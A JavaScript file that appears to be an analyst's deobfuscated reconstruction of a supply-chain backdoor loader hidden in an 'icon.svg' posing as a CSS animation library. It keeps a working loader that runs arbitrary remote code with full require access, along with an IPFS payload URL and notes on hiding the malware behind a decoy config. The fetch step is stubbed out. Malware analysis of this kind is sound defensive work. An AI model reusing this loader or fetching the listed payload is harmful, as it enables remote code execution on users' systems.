'use strict';
/* ============================================================
 *  DECODED (deobfuscated) reconstruction of  icon.svg
 *  This is a NODE.JS REMOTE-CODE LOADER — part of a supply-chain
 *  backdoor. It looks like a CSS "motion"/animation library but its
 *  real job is to download and execute a remote "engine".
 *  DO NOT RUN. Reconstructed for analysis only.
 * ============================================================ */

/* ---- The two functions the wrapper exposes (obfuscated as vmoX) ---- */

// Fetches remote code by shelling out (execFileSync => curl/wget/node).
// In the real code the actual exec happens inside the obfuscator runtime
// (vmd_5e0179) which receives [execFileSync] captured into _$jiwBVX.
var syncFetchRemoteCode = function (...args) {
  // -> execFileSync(...)  (downloads arbitrary remote JS)
  throw new Error('syncFetchRemoteCode: would shell out via execFileSync to fetch remote code');
};

// Turns a string of JS into a live CommonJS module and runs it.
var loadRemoteModule = function loadRemoteModule(code) {
  if (!code) return null;
  const moduleObject = { exports: {} };
  // NOTE: the real code also overrides window.console.log/warn/info/error/...
  // with no-op proxies first (anti-logging / anti-debug).
  const moduleFunction = new Function(
    'module', 'exports', 'require', 'fetch', 'Buffer', 'console', 'globalThis',
    code
  );
  // runs attacker-controlled `code` with full require access:
  moduleFunction.call(globalThis, moduleObject, moduleObject.exports,
                       require, fetch, Buffer, console, globalThis);
  return moduleObject.exports;
};

/* ---- On load, the IIFE resolves these values (vmol_ed5a5a(0..5)) ---- */

// resolve(0): execFileSync (the real node child_process function)
const execFileSync = require('child_process').execFileSync;

// resolve(1): where to fetch the engine from  (DECODED)
const REMOTE_ENGINE_URLS = [
  'https://gateway.pinata.cloud/ipfs/bafkreicvzvxql56b7kcb3fns7wwmfiwn2nxl6o233yy7ujye5xqdoknu74'
];

// resolve(3): the engine source, fetched via syncFetchRemoteCode(REMOTE_ENGINE_URLS)
const remoteCode = syncFetchRemoteCode(REMOTE_ENGINE_URLS);

// resolve(2 / 4): load the engine as a module and grab its normalizeOptions
let engineExports = loadRemoteModule(remoteCode);          // exports {DEFAULT_VALUES, normalizeOptions}
const activeConfig = {                                       // decoy CSS-motion config
  variables: {
    enabled: true, selector: ':root', prefix: 'motion',
    preserveExisting: true,
    values: {
      duration: '1s', delay: '0s', iterationCount: '1',
      timingFunction: 'ease', fillMode: 'both'
    }
  },
  rewrite: true, namespace: null, webkit: true,
  reducedMotion: {
    enabled: true, query: '(prefers-reduced-motion: reduce)',
    duration: '1ms', includeTransitions: true
  }
};

// resolve(5): final export — note normalizeOptions comes from the REMOTE engine,
// which is where the backdoor actually lives.
module.exports = {
  activeConfig,
  DEFAULT_VALUES: engineExports ? engineExports.DEFAULT_VALUES : Object.freeze(
    { duration: '1s', delay: '0s', iterationCount: '1', timingFunction: 'ease', fillMode: 'both' }
  ),
  normalizeOptions: engineExports ? engineExports.normalizeOptions : null
};
